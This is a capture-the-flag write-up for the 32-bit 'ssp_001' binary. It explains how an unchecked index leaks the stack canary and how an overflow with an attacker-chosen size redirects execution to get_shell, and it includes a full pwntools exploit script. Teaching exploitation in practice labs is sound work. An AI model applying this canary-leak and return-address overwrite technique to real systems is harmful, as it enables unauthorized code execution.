# CTF Writeup: ssp_001

## Challenge Overview
**Binary Name:** `ssp_001`
**Architecture:** 32-bit (x86)
**Protections:** Stack Canary (SSP) Enabled, NX Enabled, PIE Disabled.
**Objective:** Bypass the Stack Smashing Protector (SSP) and execute the hidden `get_shell()` function.

## Vulnerability Analysis

The `ssp_001.c` source code contains two critical vulnerabilities that, when chained together, allow for Remote Code Execution (RCE).

### 1. Out-Of-Bounds (OOB) Read (Canary Leak)
The `[P]rint the box` functionality allows users to read bytes from the `box` array using an unvalidated index:

```c
void print_box(unsigned char *box, int idx) {
  printf("Element of index %d is : %02x\n", idx, box[idx]);
}
```

Since `idx` is not checked against the bounds of the `box` array (size 64), we can supply an index greater than 63 to read memory further down the stack. This is the mechanism we use to leak the Stack Canary.

### 2. Unbounded Buffer Overflow
The `[E]xit` functionality prompts for a name size and then reads that many bytes into a statically sized 64-byte buffer:

```c
printf("Name Size : ");
scanf("%d", &name_len);
printf("Name : ");
read(0, name, name_len);
```

Because `name_len` is user-controlled, we can trigger a buffer overflow. However, because SSP is enabled, simply overflowing the buffer will crash the program when the canary check fails before returning.

---

## Visualizing the Stack Layout

To successfully bypass the canary and overwrite the Instruction Pointer (EIP), we must understand the exact memory layout of the stack frame.

```text
High Memory (Bottom of Stack)
=============================
|      ... Previous Frame   |
+---------------------------+
|   Return Address (EIP)    | <- Target: Overwrite with get_shell (0x080486b9)
+---------------------------+  ^
|        Saved EBP          |  | 4 bytes
+---------------------------+  ^
|      Saved Registers      |  | 4 bytes
|        (edi/ebx)          |  |
+---------------------------+  ^
|      Stack Canary         | <- [ebp - 0x8] (Must be restored exactly!)
+---------------------------+  ^
|           ...             |  |
|      Junk / Padding       |  | 64 bytes
|           ...             |  |
+---------------------------+  |
|       name buffer         | <- [ebp - 0x48] (Overflow begins here)
+---------------------------+
|           ...             |
|        box array          | <- [ebp - 0x88] (OOB read base)
+---------------------------+
=============================
Low Memory (Top of Stack)
```

### Offset Calculations
1. **Canary Leak Offset:**
   The distance from the `box` array to the Stack Canary is:
   `0x88 (box offset) - 0x8 (canary offset) = 0x80 (128 bytes)`
   By reading indices `128, 129, 130, 131`, we can reconstruct the 4-byte canary.

2. **Payload Offsets:**
   Starting from the `name` buffer:
   - `64` bytes of padding to reach the Canary.
   - `4` bytes to overwrite the Canary (with the leaked value).
   - `8` bytes of padding to overwrite saved registers and EBP.
   - `4` bytes to overwrite the Return Address with `get_shell`.

---

## Exploit Strategy

1. **Leak the Canary:** Loop 4 times sending the `[P]` command to read indices 128-131. Construct the 32-bit integer from these leaked bytes (keeping little-endian format in mind).
2. **Trigger Overflow:** Send the `[E]` command and provide a large `Name Size` (e.g., 100).
3. **Smash the Stack:** Send the carefully crafted payload:
   `[64 bytes A] + [Leaked Canary] + [8 bytes B] + [Address of get_shell]`
4. **Get Shell:** The `main` function returns, the canary check passes, and execution jumps to our shell.

---

## Exploit Script (pwntools)

```python
from pwn import *

context.arch = 'i386'
context.os = 'linux'

p = process('./ssp_001')
get_shell_addr = 0x080486b9

def get_canary_byte(index):
    p.sendlineafter(b'> ', b'P')
    p.sendlineafter(b'Element index : ', str(index).encode())
    p.recvuntil(b'is : ')
    return int(p.recvline().strip(), 16)

log.info("Phase 1: Leaking the Stack Canary")
canary = 0
for i in range(4):
    byte_val = get_canary_byte(128 + i)
    canary |= (byte_val << (8 * i))

log.success(f"Leaked Canary: {hex(canary)}")

log.info("Phase 2: Smashing the stack")
p.sendlineafter(b'> ', b'E')

payload_size = 100
p.sendlineafter(b'Name Size : ', str(payload_size).encode())

payload = b'A' * 64            # Padding to canary
payload += p32(canary)         # Restore canary
payload += b'B' * 8            # Padding to EIP
payload += p32(get_shell_addr) # Overwrite EIP

p.sendlineafter(b'Name : ', payload)

log.success("Payload sent! Dropping to interactive shell...")
p.interactive()
```